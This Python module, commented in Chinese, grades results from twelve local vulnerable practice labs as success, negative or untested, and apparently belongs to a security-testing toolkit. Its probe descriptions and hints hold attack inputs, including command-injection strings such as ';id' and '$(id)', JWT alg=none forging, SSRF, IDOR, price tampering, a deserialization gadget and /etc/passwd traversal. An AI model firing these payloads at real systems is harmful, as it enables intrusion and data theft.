"""P4-04 靶场验证器：12 个靶场 × 三态（success / negative / untested）判定。

定位：这是**判定器**，不是执行器。

  * 零网络 —— 不 import httpx / socket / requests，不发请求、不读环境变量、不写文件。
    真实观测（状态码 / body 摘要 / 耗时 / 错误串 / flag 形态串 / 计数器）由调用方
    喂进来；「怎么打」只写在 ``LABS[i]["probe"]`` 与 ``PROBE_HINTS`` 里。
  * 纯函数 —— ``verify()`` / ``verify_all()`` / ``coverage()`` 同输入同输出。
  * 三态严格 —— 缺观测一律 ``untested``，绝不默认 success/negative：P4-05 的报告
    必须能区分「没打」「打不成」「打成了」。

判据不是常量（同一 lab 三种观测 → 三种结论）::

    cmdi 200 + "uid=1000(labuser)"       -> success（注入命令真执行了）
    cmdi 200 + 只有 ping statistics        -> negative（打得通但没成）
    cmdi 400 + "ping: invalid host name"   -> negative（安全模式挡住）
    cmdi {}（压根没观测）                   -> untested（没打，不是打不成）

每个 lab 的 ``criteria`` 逐层求值：状态集合 → 失败标记 → 硬计数器 → JSON 字段规则
→ 成功回显 → 必须标记 → flag 形态串。任何一层不过即 negative，并给出可复现的
reason 与 signals。

用法::

    from app.labs.lab_verifier import enumerate_labs, verify, verify_all, coverage

    enumerate_labs()                       # 12 项登记表（含 probe / 判据说明）
    verify(obs, lab_id="cmdi")             # 单靶场判定
    report = verify_all({"cmdi": obs})     # 12 靶场批量判定 + coverage
    report["coverage"]["untested_labs"]    # 这轮没观测到的靶场
"""
from __future__ import annotations

import json
import re
from enum import Enum
from typing import Any, Iterable, Mapping

__all__ = [
    "LABS",
    "LAB_IDS",
    "PROBE_HINTS",
    "LabState",
    "UnknownLabError",
    "coverage",
    "enumerate_labs",
    "flag_candidates",
    "lab_by_id",
    "looks_like_flag",
    "verify",
    "verify_all",
]


class LabState(str, Enum):
    """一次靶场观测的三种结论；值同时是报告里的字符串，便于 JSON 落盘。"""

    SUCCESS = "success"     # 判据全过：真的打成了（拿到 flag / 越权数据 / 命令回显）
    NEGATIVE = "negative"   # 打不成：被拒、被挡、或无利用回显（含「打得通但没成」）
    UNTESTED = "untested"   # 没打：没有观测，或观测不足以判定（禁止默认成功/失败）


class UnknownLabError(KeyError):
    """lab_id 不在 12 个靶场登记表内。"""


#: 与 ``app/agent/flags.py`` 同一条原则：PREFIX{payload} 才算候选。普通文本里出现
#: "flag" 这个词（``robots.txt`` 诱饵、``X-Flag: none`` 响应头）一律不算命中 ——
#: labs/flag 靶场就是拿这个原则做反例的。
FLAG_SHAPE_RE = re.compile(
    r"(?<![A-Za-z0-9_])([A-Za-z][A-Za-z0-9_]{1,31})\{([A-Za-z0-9_\-+=!@#$%^&*.]{4,128})\}"
)


def flag_candidates(text: Any) -> list[str]:
    """返回文本里所有 PREFIX{...} 形态候选（按出现顺序去重）。"""
    if text is None:
        return []
    if isinstance(text, (list, tuple, set)):
        out: list[str] = []
        for item in text:
            for value in flag_candidates(item):
                if value not in out:
                    out.append(value)
        return out
    found: list[str] = []
    for match in FLAG_SHAPE_RE.finditer(_as_text(text)):
        value = match.group(0)
        if value not in found:
            found.append(value)
    return found


def looks_like_flag(text: Any) -> bool:
    return bool(flag_candidates(text))


# 观测（observation）约定字段。多传的键忽略，少传的按缺失处理：
#   status 状态码（0/None = 没回包）| body 文本或摘要 | headers 响应头（小写化比对）
#   elapsed_ms 耗时 | error 传输层错误串 | flag / flags 已提取的 flag
#   json 解析后的 body | counts 旁路计数器（sink 命中 / 回连数 / 断言数）| notes 附注
OBS_FIELDS = ("status", "body", "headers", "elapsed_ms", "error",
              "flag", "flags", "json", "counts", "notes")


def _as_text(value: Any) -> str:
    if value is None:
        return ""
    if isinstance(value, str):
        return value
    if isinstance(value, (bytes, bytearray)):
        return bytes(value).decode("utf-8", "replace")
    if isinstance(value, Mapping):
        try:
            return json.dumps(value, ensure_ascii=False, sort_keys=True, default=str)
        except (TypeError, ValueError):
            return str(value)
    if isinstance(value, (list, tuple, set)):
        return " ".join(_as_text(item) for item in value)
    return str(value)


def _as_int(value: Any) -> int | None:
    if isinstance(value, bool):
        return None
    if isinstance(value, int):
        return value
    if isinstance(value, float):
        return int(value)
    if isinstance(value, str) and value.strip().lstrip("-").isdigit():
        return int(value.strip())
    return None


def _as_num(value: Any) -> float | None:
    if isinstance(value, bool):
        return None
    if isinstance(value, (int, float)):
        return float(value)
    if isinstance(value, str):
        try:
            return float(value.strip())
        except ValueError:
            return None
    return None


def _normalize(observation: Mapping[str, Any] | None) -> dict[str, Any]:
    """把调用方给的观测整理成内部形态（只取值，不校验业务语义）。"""
    if observation is None:
        return {}
    if not isinstance(observation, Mapping):
        raise TypeError(f"observation 必须是 mapping，收到 {type(observation).__name__}")
    obs: dict[str, Any] = {
        key: observation[key] for key in OBS_FIELDS if observation.get(key) is not None
    }
    headers = obs.get("headers")
    if isinstance(headers, Mapping):
        obs["headers"] = {str(k).lower(): _as_text(v) for k, v in headers.items()}
    counts = obs.get("counts")
    if isinstance(counts, Mapping):
        obs["counts"] = {
            str(name): num for name, value in counts.items() if (num := _as_num(value)) is not None
        }
    if "status" in obs:
        obs["status"] = _as_int(obs["status"])
    return obs


def _has_payload(obs: Mapping[str, Any]) -> bool:
    """观测里有没有任何可判定内容；没有就是 untested（不是 negative）。"""
    if obs.get("status") is not None:
        return True
    return any(bool(obs.get(key)) for key in
               ("body", "error", "flag", "flags", "json", "counts", "notes"))


def _haystack(obs: Mapping[str, Any]) -> str:
    """标记匹配的统一语料：body + 错误串 + JSON + flag + 响应头 + 附注，全部小写。"""
    parts = [_as_text(obs.get(key)) for key in
             ("body", "error", "json", "flag", "flags", "headers", "notes")]
    return "\n".join(part for part in parts if part).lower()


def _parsed_json(obs: Mapping[str, Any]) -> Any:
    given = obs.get("json")
    if isinstance(given, (Mapping, list)):
        return given
    body = _as_text(obs.get("body")).strip()
    if not body or body[0] not in "{[":
        return None
    try:
        return json.loads(body)
    except (ValueError, TypeError):
        return None


# --------------------------------------------------------- 比较与逐层判定
_NUM_OPS = {
    ">": lambda a, b: a > b,
    "<": lambda a, b: a < b,
    ">=": lambda a, b: a >= b,
    "<=": lambda a, b: a <= b,
}


def _compare(op: str, left: Any, right: Any) -> bool:
    if op == "contains":
        return _as_text(right).lower() in _as_text(left).lower()
    if op == "not_contains":
        return _as_text(right).lower() not in _as_text(left).lower()
    left_num, right_num = _as_num(left), _as_num(right)
    if op in ("==", "!="):
        if left_num is not None and right_num is not None:
            equal = left_num == right_num
        elif isinstance(left, bool) or isinstance(right, bool):
            equal = bool(left) == bool(right)
        else:
            equal = left == right
        return equal if op == "==" else not equal
    if op not in _NUM_OPS:
        raise ValueError(f"不支持的比较符 {op!r}")
    if left_num is None or right_num is None:
        return False
    return _NUM_OPS[op](left_num, right_num)


def _field_of(payload: Any, field: str) -> tuple[bool, Any]:
    """按点路径取字段；返回 (是否存在, 值)。"""
    current = payload
    for part in field.split("."):
        if isinstance(current, Mapping) and part in current:
            current = current[part]
        elif isinstance(current, list) and part.isdigit() and int(part) < len(current):
            current = current[int(part)]
        else:
            return False, None
    return True, current


def _operand(payload: Any, value: Any) -> Any:
    """字段间比较：值写成同一 JSON 里另一个数值键名时，取那个键的值。

    例：business 的 ``("paid", "<", "total")`` —— 成交价必须低于购物车总价，
    而不是和一个叫 "total" 的字符串比大小。
    """
    if isinstance(value, str) and isinstance(payload, Mapping):
        present, other = _field_of(payload, value)
        if present and _as_num(other) is not None:
            return other
    return value


def _check_json_rules(payload: Any, rules: Iterable[tuple[str, str, Any]]) -> tuple[bool, str, list[str]]:
    checks: list[str] = []
    for field, op, value in rules:
        if payload is None:
            return False, f"回包不是可解析 JSON，无法判定字段 {field}", checks
        present, actual = _field_of(payload, field)
        if not present:
            return False, f"JSON 字段 {field} 不存在（没有拿到目标对象）", checks
        expected = _operand(payload, value)
        ok = _compare(op, actual, expected)
        checks.append(f"{field}{op}{expected!r}:{'ok' if ok else 'fail'}")
        if not ok:
            return False, f"JSON 字段判定失败：{field}={actual!r} 不满足 {op} {expected!r}", checks
    return True, "", checks


def _check_counters(
    observed: Mapping[str, Any], rules: Iterable[tuple[str, str, float]], *, strict: bool
) -> tuple[bool, str, list[str]]:
    checks: list[str] = []
    for name, op, threshold in rules:
        if name not in observed:
            if strict:  # 判据依赖的计数器缺失不能默认通过
                return False, f"缺计数器 {name}（判据依赖它，不能默认通过）", checks
            checks.append(f"{name}:absent")
            continue
        value = observed[name]
        ok = _compare(op, value, threshold)
        checks.append(f"{name}={value:g}{op}{threshold:g}:{'ok' if ok else 'fail'}")
        if not ok:
            return False, f"计数器 {name}={value:g} 不满足 {op} {threshold:g}", checks
    return True, "", checks


def _judge(lab: Mapping[str, Any], obs: Mapping[str, Any]) -> tuple[LabState, str, dict[str, Any]]:
    """按 lab 的 criteria 逐层判定；返回 (state, reason, signals)。"""
    criteria = lab["criteria"]
    expect = criteria.get("expect_status")
    status = obs.get("status")
    error = _as_text(obs.get("error")).strip()
    haystack = _haystack(obs)
    candidates = flag_candidates(
        [obs.get("flag"), obs.get("flags"), obs.get("body"), obs.get("json"), obs.get("notes")]
    )
    signals: dict[str, Any] = {
        "lab_id": lab["id"],
        "status": status,
        "elapsed_ms": _as_num(obs.get("elapsed_ms")),
        "flag_candidates": candidates,
        "matched_markers": [],
        "failed_markers": [],
        "counter_checks": [],
        "json_checks": [],
        "criteria": sorted(criteria),
    }

    if not _has_payload(obs):  # 1) 没观测 -> untested（绝不推断）
        return (LabState.UNTESTED,
                "缺观测：没有 status/body/error/flag/counts 任何一项，视为没打（不是打不成）",
                signals)

    if error:  # 2) 传输层：连不上 / 超时 / 回包带错误串
        reason = (f"传输层失败：{error[:200]}" if not status
                  else f"状态可读但回包带错误串：{error[:200]}")
        return (LabState.NEGATIVE, reason, signals)

    if expect is not None:  # 3) 状态码不在「通路成立」集合里就是 negative
        if not status:
            return (LabState.NEGATIVE, "没有收到回包（status 缺失或 0）", signals)
        if status not in expect:
            return (LabState.NEGATIVE,
                    f"HTTP {status} 不在判据状态 {list(expect)} 内：通路被拒或目标不存在",
                    signals)

    failed = [m for m in criteria.get("fail_markers", ()) if m.lower() in haystack]  # 4)
    signals["failed_markers"] = failed
    if failed:
        return (LabState.NEGATIVE, f"回包命中失败标记 {failed[:3]}：漏洞路径被挡", signals)

    ok, reason, checks = _check_counters(  # 5) 硬计数器（旁路证据）
        obs.get("counts") or {}, criteria.get("counters", ()), strict=True
    )
    signals["counter_checks"] = checks
    if not ok:
        return (LabState.NEGATIVE, reason, signals)

    ok, reason, soft_checks = _check_counters(  # 6) 软计数器：给了才校验
        obs.get("counts") or {}, criteria.get("counters_if_present", ()), strict=False
    )
    signals["counter_checks"].extend(soft_checks)
    if not ok:
        return (LabState.NEGATIVE, reason, signals)

    rules = tuple(criteria.get("json_rules", ()))  # 7) JSON 字段规则
    if rules:
        ok, reason, json_checks = _check_json_rules(_parsed_json(obs), rules)
        signals["json_checks"] = json_checks
        if not ok:
            return (LabState.NEGATIVE, reason, signals)

    wanted = tuple(criteria.get("success_markers", ()))  # 8) 成功回显
    matched = [m for m in wanted if m.lower() in haystack]
    signals["matched_markers"] = matched
    if wanted and not matched:
        return (LabState.NEGATIVE,
                "通路成立但回包里没有任何利用回显（只有正常响应，没有控制迹象）", signals)

    missing = [m for m in criteria.get("require_all", ()) if m.lower() not in haystack]  # 9)
    if missing:
        return (LabState.NEGATIVE, f"回包缺必需标记 {missing[:3]}：只拿到一半链路", signals)

    if criteria.get("flag_required") and not candidates:  # 10) flag 强形态串
        return (LabState.NEGATIVE,
                "回包里没有 PREFIX{...} 形态串：拿到通路但没有 flag（弱特征不算命中）",
                signals)

    parts = [f"HTTP {status}" if status else "静态观测"]  # 11) 全过 -> success
    if matched:
        parts.append("回显 " + ",".join(matched[:3]))
    if candidates:
        parts.append("flag " + candidates[0])
    if signals["counter_checks"]:
        parts.append("计数器 " + ",".join(signals["counter_checks"][:3]))
    if signals["json_checks"]:
        parts.append("字段 " + ",".join(signals["json_checks"][:3]))
    return (LabState.SUCCESS, "判据全部满足（" + "；".join(parts) + "）", signals)


# ------------------------------------------------------------- 12 个靶场
#: 顺序即 PLAN-MASTER §1.2 的顺序：L1 L2 blind business cmdi flag idor phar
#: placeholder ratelimit source sx-lab-web。criteria 是判据本体，供 _judge 逐层求值。
LABS: tuple[dict[str, Any], ...] = (
    {
        "id": "L1", "name": "L1 变体靶场（graphql/jwt/oauth/js/ssrf，5 项 × a/b）",
        "kind": "http", "target": "http://127.0.0.1:18100", "port": 18100,
        "probe": "POST /graphql introspection + __type 枚举 flag_graphql；/jwt/login 取 kid → "
                 "/jwks 目录遍历读密钥 → 重签 HS256 → /jwt/admin（b 用 alg=none）；"
                 "/oauth/authorize 前缀绕过；GET /app.js 提 sk-lab-* → /api/v1/internal/debug；"
                 "/ssrf?url=<OOB> 后看 /_lab/ssrf_hits（参考 scripts/labs/verify_lab_l1.py）",
        "success_when": "漏洞路径 200/302 且回包出现运行时随机 flag{...}；"
                        "ssrf 还要求 /_lab/ssrf_hits 计数增长（盲回包 + 回连证据）",
        "negative_when": "401/403；或 200 但 data 空 / \"introspection disabled\" / 签名不认；"
                         "或盲 SSRF 回包正确但 hits 计数不涨（服务端没真发请求）",
        "requires": ("docker", "sentinel-net", "lab-l1:18100"),
        "criteria": {"expect_status": (200, 302), "flag_required": True,
                     "fail_markers": ("introspection disabled", "unauthorized",
                                      "invalid signature", "unsupported alg")},
    },
    {
        "id": "L2", "name": "L2 内网 pivot 靶场（edge:18200 → app:18201 / db:18202）",
        "kind": "http", "target": "http://127.0.0.1:18200", "port": 18200,
        "probe": "POST /login {username,password} 拿 labsess → GET /proxy?url="
                 "http://lab-l2-app:18201/internal/flag（只放通内网前缀）→ 与 /flag/pivot "
                 "对照一致性；db 侧 /api/v1/query 要凭证，属负向对照",
        "success_when": "/proxy 返回 ok=true 且 body 里 /internal/flag 的 flag{pivot_...} 与 "
                        "/flag/pivot 一致 —— 真的是从内网打进去的",
        "negative_when": "401 login_required；403 host_not_allowed（前缀挡住）；"
                         "502 upstream_unreachable（出口通但内网不通）；"
                         "200 但 body 是 /internal/version 之类非 flag 页",
        "requires": ("docker", "lab-l2-internal", "三容器 edge/app/db"),
        "criteria": {"expect_status": (200,), "json_rules": (("ok", "==", True),),
                     "flag_required": True,
                     "fail_markers": ("login_required", "host_not_allowed",
                                      "upstream_unreachable", "app_unreachable",
                                      "bad_upstream_body")},
    },
    {
        "id": "blind", "name": "blind 盲打登录靶场（字段名先从页面读出来，端口 18204）",
        "kind": "http", "target": "http://127.0.0.1:18204", "port": 18204,
        "probe": "GET /auth/signin 读页面字段名（account/secret/captcha，不猜）→ "
                 "POST /auth/signin 置 signed_in → GET /v2/member/8/purchases（别人的 "
                 "member_id）拿他人订单",
        "success_when": "200 且 JSON 里 member == \"8\"（当前身份读到他人订单，越权成立），"
                        "purchases 非空",
        "negative_when": "401 unauthorized / invalid（字段名猜错或没登录）；404；"
                         "或 200 但 member 仍是自己的 7（只登录成功，没越权）",
        "requires": ("http", "PIL（/captcha.png 渲染）"),
        "criteria": {"expect_status": (200,), "json_rules": (("member", "!=", "7"),),
                     "require_all": ("purchases",),
                     "fail_markers": ("unauthorized", "invalid")},
    },
    {
        "id": "business", "name": "business 业务逻辑靶场（价格篡改/负数数量/重复退款）",
        "kind": "http", "target": "http://127.0.0.1:18201", "port": 18201,
        "probe": "POST /cart/add {sku,qty} → GET /cart 求 total → POST /cart/checkout "
                 "{price:1} 篡改成交价 → GET /order/{order_id} 读 paid/total；再用 qty<0 与 "
                 "/order/{id}/refund 打反复退款，_state 取 checkouts 计数",
        "success_when": "200 且订单里 paid < total（服务端信了客户端价格），"
                        "或重复退款使 refunded > paid",
        "negative_when": "400 \"price does not match cart total\" / \"cart is empty\""
                         "（safe 模式校验）；404；或 200 但 paid == total（只是正常下单）",
        "requires": ("http",),
        "criteria": {"expect_status": (200,), "json_rules": (("paid", "<", "total"),),
                     "fail_markers": ("price does not match cart total", "cart is empty",
                                      "price must be an integer", "refund exceeds")},
    },
    {
        "id": "cmdi", "name": "cmdi 命令注入靶场（/ping 与 /dns 两个注入点，端口 18203）",
        "kind": "http", "target": "http://127.0.0.1:18203", "port": 18203,
        "probe": "GET /ping?host=127.0.0.1;id（再试 $(id)、`id`、|whoami）看 output 里的"
                 "注入回显；DNS 侧 /dns?host=x;nslookup <OOB_DOMAIN> 后查 /_sink 的 "
                 "lookups；/_state 取 pings / dns 计数",
        "success_when": "200 且 output 出现注入命令的真实回显（uid=1000(labuser) / labuser / "
                        "Linux lab），且 /_state 计数增长",
        "negative_when": "400 \"invalid host\" 或 body 只有 \"ping: invalid host name\""
                         "（safe 模式白名单）；或只有 ping statistics、没有注入回显",
        "requires": ("http",),
        "criteria": {"expect_status": (200,),
                     "fail_markers": ("ping: invalid host name", "invalid host"),
                     "success_markers": ("uid=1000(labuser)", "gid=1000(labuser)",
                                         "labuser", "linux lab"),
                     "counters_if_present": (("pings", ">=", 1),)},
    },
    {
        "id": "flag", "name": "flag 靶场（flag / noflag 双模式，弱特征诱饵，端口 18205）",
        "kind": "http", "target": "http://127.0.0.1:18205", "port": 18205,
        "probe": "GET /robots.txt 与 / 读诱饵 → POST /login 拿 sid → GET /dashboard（HTML "
                 "注释）与 GET /flag（JSON）；/flag.txt 做模式对照",
        "success_when": "回包里出现 FLAG{...} 强形态串（flag 模式的 /flag 或 dashboard 注释）",
        "negative_when": "只有词 \"flag\"（robots.txt 诱饵、响应头 X-Flag: none）；"
                         "body 含 \"flag parsing disabled\" / \"the flag is not here\""
                         "（noflag 模式）；/flag.txt 404",
        "requires": ("http",),
        "criteria": {"expect_status": (200,), "flag_required": True,
                     "fail_markers": ("flag parsing disabled", "the flag is not here")},
    },
    {
        "id": "idor", "name": "idor 越权靶场（safe:18181 / vuln:18182 双端口对照）",
        "kind": "http", "target": "http://127.0.0.1:18182", "port": 18182,
        "probe": "POST /login {username:\"alice\"} 拿 sid → GET /api/users/bob/orders（他人"
                 "对象）→ 对照 GET /api/admin/users（角色校验）；同请求打到 safe 端口",
        "success_when": "200 且 JSON 里 user == \"bob\"：alice 的会话读到了 bob 的订单",
        "negative_when": "403 reason object_owner_check / partial_check；401 unauthorized；"
                         "404 not found；或 200 但 user 仍是 alice（自读自，越权没成立）",
        "requires": ("http", "两个端口（18181 safe 对照组）"),
        "criteria": {"expect_status": (200,), "json_rules": (("user", "!=", "alice"),),
                     "require_all": ("orders",),
                     "fail_markers": ("object_owner_check", "partial_check",
                                      "unauthorized", "not found")},
    },
    {
        "id": "phar", "name": "phar 反序列化靶场（上传 + /run 触发 gadget，端口 18202）",
        "kind": "http", "target": "http://127.0.0.1:18202", "port": 18202,
        "probe": "构造含 cmd=echo:<MARKER> 或 touch:/tmp/hit 的序列化 blob → POST /upload?"
                 "name=a.jpg → GET /run?file=a.jpg → /_state 看 triggers / hits",
        "success_when": "200 且 triggered=true、gadget 生效（echo 回显 / 文件落地），"
                        "/_state triggers ≥1",
        "negative_when": "POST /upload 404（noupload 模式：没有上传点，应报「无上传点」）；"
                         "/run 404 not found；\"no serialized metadata in file\"；"
                         "\"no gadget command in metadata\"",
        "requires": ("http",),
        "criteria": {"expect_status": (200,), "json_rules": (("triggered", "==", True),),
                     "success_markers": ("cfg::__destruct", "effect"),
                     "counters_if_present": (("triggers", ">=", 1),),
                     "fail_markers": ("no serialized metadata", "no gadget command",
                                      "unserialize failed", "unsupported")},
    },
    {
        "id": "placeholder", "name": "placeholder 三步链靶场（token→session→code，18191）",
        "kind": "http", "target": "http://127.0.0.1:18191", "port": 18191,
        "probe": "GET /step1 拿 token → GET /step2?token=... 拿 session（token 一次性）→ "
                 "POST /step3 {session, code:\"1234\"} 拿 flag；再重放 step2 验 token 复用被拒",
        "success_when": "200 且 ok=true 且 body 出现 FLAG{...}（三步链路都走对）",
        "negative_when": "403 token required / session required / bad code / token already "
                         "used；直接 POST /step3 无 session",
        "requires": ("http",),
        "criteria": {"expect_status": (200,), "flag_required": True,
                     "fail_markers": ("token required", "session required", "bad code",
                                      "already used")},
    },
    {
        "id": "ratelimit", "name": "ratelimit 限流+验证码靶场（60s 窗口 / soft limit 5）",
        "kind": "http", "target": "http://127.0.0.1:18192", "port": 18192,
        "probe": "窗口内连打 GET /api/limited ≥10 次（第 6 次应 429）→ 从 429 取 captcha_id "
                 "→ GET /api/captcha?captcha_id=... 取码（LAB_DEBUG=1 带 X-Lab-Captcha）→ "
                 "POST /api/submit {captcha_id, code} 解锁后继续打 /api/limited",
        "success_when": "200 且 hit > 5（soft limit 被绕过），或验证码算出后 submit 200 并重置计数",
        "negative_when": "429 \"rate limited\"（限流生效，只到墙）；429 captcha_required"
                         "（升级到验证码没解）；429 wrong captcha；或 200 但 hit ≤ 5"
                         "（只是普通请求，没打到边界）",
        "requires": ("http", "PIL（/api/captcha 渲染 PNG）", "同 IP 60s 窗口"),
        "criteria": {"expect_status": (200,), "json_rules": (("hit", ">", 5),),
                     "fail_markers": ("rate limited", "captcha_required", "wrong captcha",
                                      "unknown captcha")},
    },
    {
        "id": "source", "name": "source 静态源码审计语料（node/php/java + negative 反例集）",
        "kind": "static", "target": "labs/source/{node,php,java,negative}", "port": None,
        "probe": "用 source_audit 对 labs/source/node、php、java 各跑一遍，与各自 "
                 "expected.json 的 (file,line,type) 对齐；再对 labs/source/negative 跑一遍"
                 "验零误报（负向对照是硬要求）",
        "success_when": "expected 正例全部命中（missing_expected=0），且 negative 语料"
                        "误报 false_positives=0",
        "negative_when": "0 命中（引擎没看出来）；命中少于 expected；negative 语料出现误报"
                         "（误报也算打不成）",
        "requires": ("本地文件（无网络 / 无容器）",),
        "criteria": {"expect_status": None,
                     "counters": (("expected_hits", ">=", 1), ("false_positives", "==", 0)),
                     "counters_if_present": (("missing_expected", "==", 0),)},
    },
    {
        "id": "sx-lab-web", "name": "sx-lab-web 综合靶场（IDOR/JWT/竞态/LFI/SSRF/反序列化）",
        "kind": "http", "target": "http://127.0.0.1:8080", "port": 8080,
        "probe": "按 labs/sx-lab-web/verify.py 的 19 条行为断言逐条打：idor_alice_reads_bob、"
                 "jwt_alg_none_admin、jwt_weak_secret_admin、coupon_race_duplicate、"
                 "oversell_race、upload_then_read、lfi_traversal_etc_passwd、lfi_read_secret、"
                 "ssrf_to_metadata、metadata_endpoint_direct、deser_executes + 5 条负向对照",
        "success_when": "关键断言 PASS 且回包出现 SXLAB{...}/flag_like 形态串",
        "negative_when": "先查后写仍然独占（竞态没成）；401/404；上传点不存在；"
                         "反序列化 probe 只回错误",
        "requires": ("docker compose（sx-lab-web:8080）", "sentinel-net"),
        "criteria": {"expect_status": (200,), "flag_required": True,
                     "counters_if_present": (("assertions_passed", ">=", 1),
                                             ("assertions_failed", "==", 0)),
                     "fail_markers": ("unauthorized", "not_found", "unknown_flag")},
    },
)

#: 12 个靶场 id（顺序与 LABS 一致，供覆盖报告与断言使用）
LAB_IDS: tuple[str, ...] = tuple(lab["id"] for lab in LABS)

#: 每个靶场「怎么打」的可执行提示（本模块不执行，只给调用方抄）。
PROBE_HINTS: dict[str, str] = {
    "L1": "python scripts/labs/verify_lab_l1.py --base http://127.0.0.1:18100（10/10 PASS 才算打成）",
    "L2": "curl -c j -d '{\"username\":\"<U>\",\"password\":\"<P>\"}' http://127.0.0.1:18200/login；"
          "curl -b j 'http://127.0.0.1:18200/proxy?url=http://lab-l2-app:18201/internal/flag'",
    "blind": "先 GET /auth/signin 读字段名；再 POST /auth/signin 后 GET /v2/member/8/purchases",
    "business": "POST /cart/add → POST /cart/checkout {\"price\":1} → GET /order/<id> 看 paid vs total",
    "cmdi": "curl 'http://127.0.0.1:18203/ping?host=127.0.0.1;id'（再试 $(id) / |whoami），"
            "然后对比 /_state 的 pings 与 /_sink 的 lookups",
    "flag": "curl http://127.0.0.1:18205/robots.txt；登录后 GET /dashboard 与 /flag 对照",
    "idor": "POST /login {username:alice} → GET /api/users/bob/orders（vuln:18182，safe:18181 对照）",
    "phar": "POST /upload?name=a.jpg（body 为含 cmd 的序列化 blob）→ GET /run?file=a.jpg → GET /_state",
    "placeholder": "GET /step1 → GET /step2?token=... → POST /step3 {session, code:\"1234\"}",
    "ratelimit": "循环 GET /api/limited 到 429 → GET /api/captcha?captcha_id=... → POST /api/submit",
    "source": "对 labs/source/{node,php,java} 各跑一次 source_audit，再跑 labs/source/negative 验零误报",
    "sx-lab-web": "docker compose -f labs/docker-compose.labs.yml up -d；"
                  "docker exec sx-lab-web python /lab/verify.py（19/19 PASS 才算打成）",
}


# --------------------------------------------------------------- 公共 API
def _public_lab(lab: Mapping[str, Any]) -> dict[str, Any]:
    """对外形态：登记表字段浅拷贝，criteria 不出现在公开登记里。"""
    public = {key: lab[key] for key in
              ("id", "name", "kind", "target", "port", "probe",
               "success_when", "negative_when")}
    public["requires"] = list(lab["requires"])
    public["states"] = [state.value for state in LabState]
    public["probe_hint"] = PROBE_HINTS.get(lab["id"], "")
    return public


def enumerate_labs() -> list[dict]:
    """返回 12 个靶场的登记表（每次都是新的 dict，改返回值不影响注册表）。"""
    return [_public_lab(lab) for lab in LABS]


def lab_by_id(lab_id: str) -> dict:
    """按 id 取登记项（内部完整形态，含 criteria）；不存在抛 UnknownLabError。"""
    for lab in LABS:
        if lab["id"] == lab_id:
            return lab
    raise UnknownLabError(f"未知 lab_id={lab_id!r}；合法值：{list(LAB_IDS)}")


def verify(observation: Mapping[str, Any], *, lab_id: str) -> dict:
    """按单个靶场的判据判定一次观测；纯函数，不发请求、不读环境。

    返回 ``{"lab_id", "state", "reason", "signals"}``：state 是 ``LabState``
    （success / negative / untested），reason 说明卡在哪一层，signals 记录参与判定
    的证据（状态码、耗时、flag 候选、命中/未命中标记、计数器与字段检查结果）。
    非法 lab_id 抛 ``UnknownLabError``。
    """
    lab = lab_by_id(lab_id)
    state, reason, signals = _judge(lab, _normalize(observation))
    return {"lab_id": lab["id"], "state": state, "reason": reason, "signals": signals}


def verify_all(observations: Mapping[str, Mapping[str, Any]] | None) -> dict:
    """批量判定：12 个靶场一个不落，缺观测的一律 untested。

    返回 ``{"verdicts": {lab_id: verdict}, "coverage": {...}, "total": 12}``。
    ``observations`` 里出现未知 lab_id 抛 ``UnknownLabError``（不静默丢弃，否则拼写
    错误会被当成「没打」）。
    """
    observations = observations or {}
    if not isinstance(observations, Mapping):
        raise TypeError(f"observations 必须是 mapping，收到 {type(observations).__name__}")
    unknown = [key for key in observations if key not in LAB_IDS]
    if unknown:
        raise UnknownLabError(f"未知 lab_id={unknown}；合法值：{list(LAB_IDS)}")
    verdicts = {lab["id"]: verify(observations.get(lab["id"]) or {}, lab_id=lab["id"])
                for lab in LABS}
    return {"verdicts": verdicts, "coverage": coverage(verdicts), "total": len(verdicts)}


def _state_of(item: Any) -> LabState:
    raw = item.get("state") if isinstance(item, Mapping) else item
    if isinstance(raw, LabState):
        return raw
    try:
        return LabState(str(raw))
    except ValueError as exc:  # 未知状态不许混进统计
        raise ValueError(f"未知状态 {raw!r}；只接受 {[s.value for s in LabState]}") from exc


def coverage(verdicts: Any) -> dict:
    """三态计数 + untested 列表（P4-05 / 报告直接用）。

    接受三种输入：``verify_all()`` 的 ``{"verdicts": {...}}``、``{lab_id: verdict}``、
    或 verdict 列表。返回 ``{"total", "success", "negative", "untested"(计数),
    "counts", "untested_labs", "tested", "success_rate"}``。
    """
    if isinstance(verdicts, Mapping) and "verdicts" in verdicts:
        verdicts = verdicts["verdicts"]
    if isinstance(verdicts, Mapping):
        items: Iterable[Any] = [(lab_id, verdict) for lab_id, verdict in verdicts.items()]
    elif isinstance(verdicts, Iterable) and not isinstance(verdicts, (str, bytes)):
        items = [(None, verdict) for verdict in verdicts]
    else:
        raise TypeError(f"coverage() 不支持 {type(verdicts).__name__}")

    counts = {state.value: 0 for state in LabState}
    untested_labs: list[str] = []
    total = 0
    for lab_id, verdict in items:
        total += 1
        state = _state_of(verdict)
        counts[state.value] += 1
        if state is LabState.UNTESTED:
            name = lab_id or (verdict.get("lab_id") if isinstance(verdict, Mapping) else None)
            untested_labs.append(str(name) if name is not None else "<unnamed>")

    order = {lab_id: index for index, lab_id in enumerate(LAB_IDS)}
    untested_labs.sort(key=lambda name: (order.get(name, len(order)), name))
    tested = total - len(untested_labs)
    return {
        "total": total,
        "success": counts[LabState.SUCCESS.value],
        "negative": counts[LabState.NEGATIVE.value],
        "untested": counts[LabState.UNTESTED.value],
        "counts": counts,
        "untested_labs": untested_labs,
        "tested": tested,
        "success_rate": round(counts[LabState.SUCCESS.value] / total, 4) if total else 0.0,
    }
